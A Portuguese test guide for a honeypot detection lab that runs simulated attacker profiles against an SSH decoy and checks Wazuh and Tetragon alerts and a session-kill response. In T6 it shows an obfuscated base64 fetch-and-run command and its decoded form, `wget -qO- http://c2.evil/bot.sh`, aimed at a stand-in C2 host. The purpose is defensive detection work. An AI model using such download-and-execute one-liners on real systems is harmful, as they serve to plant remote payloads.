# Testes: como rodar, o que esperar e como interpretar

Onde rodar: **[101]** = terminal de root na VM 101; **[102]** = VM 102; **[ATK]** = o atacante (Proxmox: [PVE] `pct start 103 2>/dev/null; pct enter 103`; VirtualBox: ligue a VM `atacante` e [WIN] `ssh -p $P103 "$ADMIN_103@$H103"`). Os rótulos estão explicados no começo do `GUIA_INSTALACAO.md`.

Para ver os alertas de um teste no painel: **Threat Hunting → Events** (ou **Discover**), com a busca indicada e o período "Last 15 minutes". Como filtrar: `docs/CAMPOS.md`, "Filtrar no painel".

Para listar os alertas de uma janela no terminal: anote `date +%s` (na VM 102) antes do teste e rode depois:

```bash
# [102] (troque 1764680000 pelo numero anotado; --tudo mostra tambem a 110000 e a 110005)
sudo python3 ~/scripts/lab-alertas-desde.py 1764680000
```

---

## T1. Conferência da VM 101 (`hp-verifica-l1`)

```bash
# [101]
hp-verifica-l1
```

- **Esperado:** 38 linhas `OK`, três linhas `INFO` (políticas carregadas: `nenhuma`; contenção: `0 politica(s) na pasta`; corte: `OFF`) e `RESULTADO: tudo OK`.
- **Interpretação:** confere, sem atacar nada:
  - o kernel travado e em uso, o relógio, os grupos e o `sudo` do administrador;
  - o Docker, o Sysbox, o agente e os serviços do lab;
  - o Tetragon (no ar, respondendo pelo socket);
  - a isca (API, SSH, imagens, credenciais, donos dos arquivos, logs);
  - a escalada e o corte (scripts instalados, pastas com hash certo ou vazias, `wget` e `c2.evil` na isca);
  - que a VM 101 alcança o Wazuh.

  Uma linha `FALHA` diz o que conferir (ver `PROBLEMAS.md`).

## T2. Uma regra no `wazuh-logtest`

O mesmo teste do aceite da Fase 5. Passo a passo e como ler a saída: `docs/REGRAS.md`, "Testar uma regra no wazuh-logtest".

- **Esperado:** `id: '110010'` e `level: '5'`.
- **Interpretação:** o decoder lê o formato do agente, e a regra de "ferramenta de transferência em L2/L3" pega o `wget`. Rode este teste sempre que mexer nas regras.

## T3. Perfil A: reconhecimento e persistência

```bash
# [ATK]
python3 ~/atacante.py --perfil A
```

- **Esperado:** uma linha por comando (12, mais o marcador `0`), quase todas `rc=0`. Algumas podem dar `rc=1` ou `rc=127` (ex.: `crontab -l` sem crontab, `/bin/busybox` inexistente): é a resposta normal da isca.
- **No painel:**
  - `rule.id:110040`: o login `admin`, vindo do IP do atacante;
  - `rule.id:110300`: o marcador `hp-ataque=A-<id>`;
  - `data.process_exec.process.uid:166536`: todos os comandos do `admin` (`uname`, `cat`, `df`, `w`, `ps`, `mkdir`…).
- **Interpretação:** a isca é um `sshd` de verdade: cada comando do atacante **roda**, e o Tetragon vê cada programa no kernel. O log do `sshd` só mostra o login.

## T4. Perfil B: download-e-execução (as três variantes)

Com o corte **desligado** (o padrão):

```bash
# [ATK]
python3 ~/atacante.py --perfil B --variante wget
python3 ~/atacante.py --perfil B --variante curl
python3 ~/atacante.py --perfil B --variante ofuscada
```

- **Esperado:** em cada execução, `0` (marcador) e `1 whoami` com `rc=0`, e a linha `2 …` com `sem resposta`: o `wget`/`curl` fica tentando `192.0.2.1`, que não existe, até o atacante desistir (6 s).
- **No painel:** `rule.id:110040` (login `root`) e `rule.id:110010` (ferramenta de transferência) nas três variantes, inclusive na ofuscada.

## T5. Como diferenciar os atacantes nos logs

Os dois perfis saem **da mesma máquina** (mesmo IP). O que os separa:

| Sinal | Onde | Perfil A | Perfil B |
|---|---|---|---|
| usuário no log do `sshd` da isca | 110040, campo `data.dstuser` | `admin` | `root` |
| uid visto da VM 101 (o uid da isca + 165536) | `data.process_exec.process.uid` | `166536` | `165536` |
| marcador do início da sessão | 110300, `data.process_exec.process.arguments` | `hp-ataque=A-<id>` | `hp-ataque=B-<id>` |
| o `sshd` da sessão acima do comando | `full_log` (lista `ancestors`) | `/usr/sbin/sshd` da conexão do `admin` | da conexão do `root` |

Buscas prontas (**[a confirmar]** a sintaxe exata no painel 4.14):

| Para ver | Busca |
|---|---|
| os logins na isca, por usuário | `rule.id:110040` e a coluna `data.dstuser` |
| tudo o que o perfil A fez | `data.process_exec.process.uid:166536` |
| tudo o que o perfil B fez | `data.process_exec.process.uid:165536 and not data.process_exec.process.docker:*` |
| as sessões de teste e os ids | `rule.id:110300` |
| uma execução específica | `data.process_exec.process.arguments:"hp-ataque=B-20261202153000"` |
| comandos que vieram de uma sessão SSH da isca | `rule.id:110005 and full_log:"/usr/sbin/sshd"` |

Por que o uid separa: na isca, `root` é o uid 0 e o `admin` é o uid 1000. O Sysbox "desloca" os uids da isca em 165536 (passo 3.6 do guia: `0 165536 65536`), e o Tetragon mostra o uid **real**, visto da VM 101. Um `root` da VM 101 aparece como `0`.

## T6. Demonstração: variante ofuscada e corte de sessão

**Antes:** uma política de corte em `/usr/local/lib/hp/corte` (a sua, ou o exemplo `kit/exemplos-politicas/corte-sessao.yaml`; como carregar: `kit/exemplos-politicas/README.md`).

```bash
# [101] (root)
hp-politicas-hash && hp-periodo corte on
```

```bash
# [ATK]
python3 ~/atacante.py --perfil B --variante ofuscada
```

```bash
# [101] (root)
tail -2 /var/log/hp/corte-sessao.log | cut -c1-300
hp-periodo corte off
```

**O que mostrar:**

1. **O log do `sshd` não mostra o comando.** No painel, `rule.id:110040`: só "login aceito para root". O comando foi `echo d2dl…IHNo | base64 -d | sh`; nenhuma linha do `sshd` tem `wget` nem `c2.evil`.
2. **O Tetragon mostra cada passo**, em `rule.groups:tetragon and data.process_exec.process.uid:165536`:
   - `/usr/bin/base64` com `-d` (a decodificação);
   - `/bin/sh` (ou `/usr/bin/dash`) recebendo o comando decodificado;
   - `/usr/bin/wget` com os argumentos **reais**: `-qO- http://c2.evil/bot.sh`.
3. **O corte mata o `wget`:** `rule.id:110050` (o Tetragon matou o `wget` no kernel) e `rule.id:110051` (o respondedor derrubou a sessão SSH, com a latência). No atacante, a linha `2 …` termina em `SESSAO CAIU`. No `corte-sessao.log`, `"evento": "cortada"`.
4. **O fim do `wget`:** `data.process_exit.process.binary:"/usr/bin/wget"` mostra `signal: SIGKILL`.

**Medir a latência do corte** (no lab validado, a mediana foi de ~80 ms do lado do servidor). Leve o registro do atacante para a VM 101:

> **No Proxmox:** [PVE] `pct pull 103 /root/atacante-saida.jsonl /root/atacante-saida.jsonl` e depois [WIN] `scp "root@${PVE_IP}:/root/atacante-saida.jsonl" "$env:TEMP\"`
> **No VirtualBox:** [WIN] `scp -P $P103 "${ADMIN_103}@${H103}:atacante-saida.jsonl" "$env:TEMP\"`

```powershell
# [WIN]
$PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
scp -P $P101 "$env:TEMP\atacante-saida.jsonl" "${ADMIN_L1}@${H101}:"
```

```bash
# [101] (root)
python3 /home/$SUDO_USER/scripts/medir-corte.py --atacante /home/$SUDO_USER/atacante-saida.jsonl --corte /var/log/hp/corte-sessao.log
```

## T7. Escalada e webhook

Os testes do guia, Fase 7 (7.1 e 7.2), repetidos quando quiser:
- **escalada:** `ssh -p 2222 admin@$IP_101 docker ps` no atacante → `tail -1 /var/log/hp/active-response.log` na VM 101. Com a pasta `contencao` vazia: `AVISO: nenhuma politica`. Com políticas: `contencao carregada pela escalada`. Depois, `hp-periodo monitoramento`.
- **webhook:** `sudo tail -n 3 /var/log/hp-webhook/recebidos.jsonl` na VM 102: `"caminho": "/wazuh"` (integração do manager, alertas de nível ≥ 12) e `"caminho": "/notifications"` (canal do painel).
